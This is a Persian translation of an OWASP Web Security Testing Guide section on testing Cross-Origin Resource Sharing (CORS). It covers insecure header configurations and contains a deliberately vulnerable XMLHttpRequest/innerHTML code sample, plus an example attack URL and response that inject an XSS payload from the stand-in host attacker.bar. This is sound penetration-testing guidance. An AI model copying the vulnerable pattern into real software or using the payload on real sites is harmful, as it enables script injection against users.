# آزمایش اشتراک‌گذاری منابع بین‌مبدأ

*Testing Cross Origin Resource Sharing*

|شناسه|
|---|
|WSTG-CLNT-07|

## خلاصه

[اشتراک‌گذاری منابع بین‌مبدأ](https://en.wikipedia.org/wiki/Cross-origin_resource_sharing) (CORS) سازوکاری است که مرورگر وب را قادر می‌کند درخواست‌های بین‌دامنه‌ای را با استفاده از API نسخه 2 ‎XMLHttpRequest به‌شیوه‌ای کنترل‌شده انجام دهد. در گذشته، API نسخه 1 ‎XMLHttpRequest فقط اجازه می‌داد درخواست‌ها در همان مبدأ ارسال شوند، چون سیاست Same-Origin آن را محدود می‌کرد.

درخواست‌های بین‌مبدأ هدر Origin دارند که دامنه آغازکننده درخواست را مشخص می‌کند و همیشه برای سرور ارسال می‌شود. CORS پروتکل مورد استفاده بین مرورگر وب و سرور را تعریف می‌کند تا مشخص شود آیا یک درخواست بین‌مبدأ مجاز است یا نه. برای این کار از هدرهای [HTTP](https://en.wikipedia.org/wiki/Cross-origin_resource_sharing#Headers) استفاده می‌شود.

[مشخصات CORS در W3C](https://www.w3.org/TR/cors/) الزام می‌کند که برای درخواست‌های غیرساده، مثل درخواست‌هایی غیر از GET یا POST یا درخواست‌هایی که از اعتبارنامه استفاده می‌کنند، یک درخواست پیشاپیش OPTIONS باید از قبل ارسال شود تا بررسی شود آیا نوع درخواست روی داده اثر بدی خواهد داشت یا نه. درخواست پیشاپیش، روش‌ها و هدرهای مجاز توسط سرور را بررسی می‌کند، و این‌که آیا اعتبارنامه‌ها مجاز هستند یا نه. بر اساس نتیجهٔ درخواست OPTIONS، مرورگر تصمیم می‌گیرد آیا درخواست مجاز است یا نه.

### هدر Origin و Access-Control-Allow-Origin

هدر Origin همیشه توسط مرورگر در یک درخواست CORS ارسال می‌شود و مبدأ درخواست را نشان می‌دهد. هدر Origin را نمی‌توان از جاوااسکریپت تغییر داد، اما تکیه بر این هدر برای بررسی‌های کنترل دسترسی ایدهٔ خوبی نیست، چون ممکن است خارج از مرورگر جعل شود؛ پس همچنان باید بررسی کنید که پروتکل‌های سطح برنامه برای محافظت از دادهٔ حساس استفاده می‌شوند.

Access-Control-Allow-Origin یک هدر پاسخ است که توسط سرور برای نشان دادن این‌که کدام دامنه‌ها اجازه دارند پاسخ را بخوانند، استفاده می‌شود. بر اساس مشخصات CORS در W3، بر عهدهٔ کلاینت است که محدودیت دسترسی خود به دادهٔ پاسخ را بر اساس این هدر تعیین و اعمال کند.

از دیدگاه آزمایش نفوذ باید به‌دنبال پیکربندی‌های ناامن بگردید؛ مثل استفاده از wildcard به‌صورت `*` به‌عنوان مقدار هدر Access-Control-Allow-Origin که یعنی همهٔ دامنه‌ها مجازند. مثال ناامن دیگر وقتی است که سرور هدر Origin را بدون هیچ بررسی اضافه‌ای برمی‌گرداند، که می‌تواند به دسترسی به دادهٔ حساس منجر شود. توجه کنید که این پیکربندی بسیار ناامن است و عموماً قابل قبول نیست، مگر در مورد یک API عمومی که قرار است برای همه در دسترس باشد.

### Access-Control-Request-Method و Access-Control-Allow-Method

هدر Access-Control-Request-Method وقتی استفاده می‌شود که مرورگر یک درخواست پیشاپیش OPTIONS انجام می‌دهد و به کلاینت اجازه می‌دهد روش درخواست نهایی را نشان دهد. از طرف دیگر، Access-Control-Allow-Method یک هدر پاسخ است که توسط سرور برای توصیف روش‌هایی استفاده می‌شود که کلاینت‌ها اجازه دارند از آن‌ها استفاده کنند.

### Access-Control-Request-Headers و Access-Control-Allow-Headers

این دو هدر بین مرورگر و سرور برای تعیین این‌که کدام هدرها می‌توانند برای انجام یک درخواست بین‌مبدأ استفاده شوند، به کار می‌روند.

### Access-Control-Allow-Credentials

این هدر به‌عنوان بخشی از یک درخواست پیشاپیش نشان می‌دهد که درخواست نهایی می‌تواند اعتبارنامه‌های کاربر را شامل شود.

### اعتبارسنجی ورودی

XMLHttpRequest L2 (یا XHR L2) امکان ساخت درخواست بین‌دامنه‌ای را با استفاده از API ‎XHR برای حفظ سازگاری با نسخه‌های قبلی فراهم می‌کند. این قابلیت می‌تواند آسیب‌پذیری‌های امنیتی‌ای ایجاد کند که در XHR L1 وجود نداشتند. نقاط جذاب کد برای بهره‌برداری، URLهایی هستند که بدون اعتبارسنجی به XMLHttpRequest پاس داده می‌شوند؛ به‌ویژه اگر URLهای مطلق مجاز باشند، چون این کار می‌تواند به تزریق کد منجر شود. بخش دیگری از برنامه که می‌تواند مورد بهره‌برداری قرار گیرد، زمانی است که دادهٔ پاسخ کدگذاری (Escape) نشده باشد و بتوانیم آن را با ورودی کاربر کنترل کنیم.

### هدرهای دیگر

هدرهای دیگری هم در این فرایند دخیل‌اند؛ مثل Access-Control-Max-Age که مدت‌زمان کش شدن درخواست پیشاپیش در مرورگر را تعیین می‌کند، یا Access-Control-Expose-Headers که مشخص می‌سازد کدام هدرها برای قرار گرفتن در دسترس API طبق مشخصات CORS امن هستند. هر دو هدر پاسخ‌اند و در سند CORS ‎W3C تعریف شده‌اند.

## اهداف آزمایش

- شناسایی نقاط پایانی که CORS را پیاده می‌کنند.
- مطمئن شدن از این‌که پیکربندی CORS امن است یا بی‌ضرر.

## روش انجام آزمایش

ابزاری مثل [ZAP](https://www.zaproxy.org) به آزمایش‌کنندگان امکان می‌دهد هدرهای HTTP را رهگیری کنند و نحوهٔ استفاده از CORS را ببینند. آزمایش‌کنندگان باید توجه ویژه‌ای به هدر Origin داشته باشند تا متوجه شوند کدام دامنه‌ها مجازند. همچنین بازرسی دستی جاوااسکریپت ضروری است تا مشخص شود آیا کد به دلیل مدیریت نامناسب ورودی کاربر در برابر تزریق کد آسیب‌پذیر است یا نه. در ادامه چند مثال آمده است:

### مثال 1: پاسخ ناامن با Wildcard به‌صورت `*` در Access-Control-Allow-Origin

درخواست `http://attacker.bar/test.php` (به هدر 'origin' توجه کنید):

```http
GET /test.php HTTP/1.1
Host: attacker.bar
[...]
Referer: http://example.foo/CORSexample1.html
Origin: http://example.foo
Connection: keep-alive
```

پاسخ (به هدر 'Access-Control-Allow-Origin' توجه کنید:)

```http
HTTP/1.1 200 OK
[...]
Access-Control-Allow-Origin: *
Content-Length: 4
Content-Type: application/xml

[Response Body]
```

### مثال 2: مشکل اعتبارسنجی ورودی: XSS با CORS

این کد درخواستی به منبعی ارسال می‌کند که پس از کاراکتر `#` در URL آمده است و در ابتدا برای دریافت منابع از همان سرور طراحی شده بود.

کد آسیب‌پذیر:

```html
<script>
    var req = new XMLHttpRequest();

    req.onreadystatechange = function() {
        if(req.readyState==4 && req.status==200) {
            document.getElementById("div1").innerHTML=req.responseText;
        }
    }

    var resource = location.hash.substring(1);
    req.open("GET",resource,true);
    req.send();
</script>

<body>
    <div id="div1"></div>
</body>
```

مثلاً، درخواستی مثل این محتوای فایل `profile.php` را نشان می‌دهد:

`http://example.foo/main.php#profile.php`

درخواست و پاسخ تولیدشده توسط `http://example.foo/profile.php`:

```http
GET /profile.php HTTP/1.1
Host: example.foo
[...]
Referer: http://example.foo/main.php
Connection: keep-alive

HTTP/1.1 200 OK
[...]
Content-Length: 25
Content-Type: text/html

[Response Body]
```

اکنون، از آن‌جا که هیچ اعتبارسنجی URLای وجود ندارد، می‌توانیم یک اسکریپت خارجی را با URLای مانند زیر در بافت دامنهٔ `example.foo` تزریق و اجرا کنیم:

```text
http://example.foo/main.php#http://attacker.bar/file.php
```

درخواست و پاسخ تولیدشده توسط `http://attacker.bar/file.php`:

```http
GET /file.php HTTP/1.1
Host: attacker.bar
[...]
Referer: http://example.foo/main.php
origin: http://example.foo

HTTP/1.1 200 OK
[...]
Access-Control-Allow-Origin: *
Content-Length: 92
Content-Type: text/html

Injected Content from attacker.bar <img src="#" onerror="alert('Domain: '+document.domain)">
```
